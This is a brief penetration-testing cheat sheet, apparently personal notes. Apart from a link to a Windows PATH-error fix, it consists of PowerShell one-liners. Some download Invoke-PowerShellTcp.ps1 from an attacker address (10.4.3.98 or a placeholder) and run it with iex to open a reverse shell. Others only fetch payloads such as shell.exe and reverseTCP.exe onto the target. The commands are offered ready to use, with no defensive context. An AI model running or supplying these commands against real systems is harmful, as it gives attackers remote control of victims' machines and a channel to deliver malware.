### Fix "not recognized as an external command"
https://helpdeskgeek.com/how-to/fix-not-recognized-as-an-internal-or-external-command/

### Download payload and trigger the reverse shell

* `powershell iex (New-Object Net.WebClient).DownloadString('http://your-ip:your-port/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress your-ip -Port your-port`
* `powershell iex (New-Object Net.WebClient).DownloadString('http://10.4.3.98:8000/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress 10.4.3.98 -Port 4443`


### Download payload only
* `powershell -c "Invoke-WebRequest -Uri 'ip/shell.exe' -OutFile 'C:\Windows\Temp\shell.exe'"`
* `powershell "(New-Object System.Net.WebClient).Downloadfile('http://10.4.3.98:8000/reverseTCP.exe','reverseTCP.exe')"`

